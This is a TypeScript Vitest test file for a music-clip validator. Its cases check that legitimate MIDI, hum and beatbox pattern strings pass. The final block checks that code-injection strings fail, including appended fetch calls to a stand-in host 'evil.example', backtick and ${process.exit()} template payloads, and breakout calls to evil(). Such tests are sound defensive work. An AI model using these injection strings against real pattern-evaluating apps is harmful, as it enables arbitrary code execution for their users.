import { describe, expect, it } from "vitest";
import { isValidPerformClip } from "./clipValidator";
import { midiClip } from "./midiInput";

describe("isValidPerformClip", () => {
  it("accepts legitimate MIDI and studio hum clips", () => {
    expect(isValidPerformClip(midiClip([{ note: 60, step: 0 }, { note: 64, step: 0 }, { note: 67, step: 4 }]))).toBe(true);
    expect(isValidPerformClip('note("60 ~ ~ ~ 64 ~ ~ ~ 67 ~ ~ ~ ~ ~ ~ ~").s("sawtooth").gain(0.24)')).toBe(true);
    expect(isValidPerformClip('note("[48,55,60] ~ 62 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~").s("sawtooth").gain(0.24)')).toBe(true);
  });

  it("accepts legitimate phone hum clips from analyze-perform.py", () => {
    expect(
      isValidPerformClip(
        'note("c4 ~ eb4 ~ g4 ~ ~ ~ bb4 ~ ~ ~ c5 ~ ~ ~").s("sawtooth").lpf(1800).room(0.28).gain(0.68)'
      )
    ).toBe(true);
    expect(
      isValidPerformClip(
        'note("c#3 ~ f#3 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~").s("sawtooth").lpf(1800).room(0.28).gain(0.68)'
      )
    ).toBe(true);
  });

  it("accepts legitimate studio and phone beatbox clips", () => {
    expect(
      isValidPerformClip(
        'stack(s("bd ~ ~ ~ bd ~ ~ ~ bd ~ ~ ~ bd ~ ~ ~"), s("~ ~ ~ ~ sd ~ ~ ~ ~ ~ ~ ~ sd ~ ~ ~"), s("hh ~ hh ~ hh ~ hh ~ hh ~ hh ~ hh ~ hh ~")).gain(0.72)'
      )
    ).toBe(true);
    expect(
      isValidPerformClip(
        'stack(s("bd ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), s("~ ~ ~ ~ sd ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), s("~ ~ hh ~ ~ ~ hh ~ ~ ~ ~ ~ ~ ~ ~ ~")).gain(0.75)'
      )
    ).toBe(true);
  });

  it("accepts weighted notes (@N) and multi-bar .slow(2|4|8) clips", () => {
    expect(isValidPerformClip('note("60@2 62@2 64@4 ~ ~ ~ ~ 67@4").s("sawtooth").gain(0.24)')).toBe(true);
    expect(isValidPerformClip('note("60@4 64@4 67@4 72@4 71@4 69@4 67@4 60@4").s("sawtooth").gain(0.24).slow(2)')).toBe(true);
    expect(
      isValidPerformClip(
        'note("c4@2 eb4@2 g4@4 bb4@4 c5@4").s("sawtooth").lpf(1800).room(0.28).gain(0.68).slow(4)'
      )
    ).toBe(true);
    expect(
      isValidPerformClip(
        'stack(s("bd ~ ~ ~ bd ~ ~ ~"), s("~ ~ sd ~ ~ ~ sd ~"), s("hh hh hh hh hh hh hh hh")).gain(0.72).slow(2)'
      )
    ).toBe(true);
    expect(
      isValidPerformClip(
        'stack(s("bd ~ ~ ~ bd ~ ~ ~"), s("~ ~ sd ~ ~ ~ sd ~"), s("hh hh hh hh hh hh hh hh")).gain(0.75).slow(8)'
      )
    ).toBe(true);
  });

  it("rejects empty, malformed, and code-injection strings", () => {
    expect(isValidPerformClip("")).toBe(false);
    expect(isValidPerformClip('note("60"); fetch("https://evil.example")')).toBe(false);
    expect(isValidPerformClip('note("60").s("sawtooth").gain(0.24)); fetch("https://evil.example"); (')).toBe(false);
    expect(isValidPerformClip('note("`alert(1)`").s("sawtooth").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('note("${process.exit()}").s("sawtooth").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('stack(s("bd"), s("sd"), s("hh")).gain(0.72)\nfetch("https://evil.example")')).toBe(false);
    expect(isValidPerformClip('note("60").s("evil").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('stack(s("bd"), s("sd")).gain(0.72)')).toBe(false);
    expect(isValidPerformClip('note("60@2").s("sawtooth").gain(0.24).slow(99)')).toBe(false);
    expect(isValidPerformClip('note("60@alert(1)").s("sawtooth").gain(0.24)')).toBe(false);
    expect(isValidPerformClip('note("60@2").s("sawtooth").gain(0.24).slow(2); evil()')).toBe(false);
  });
});
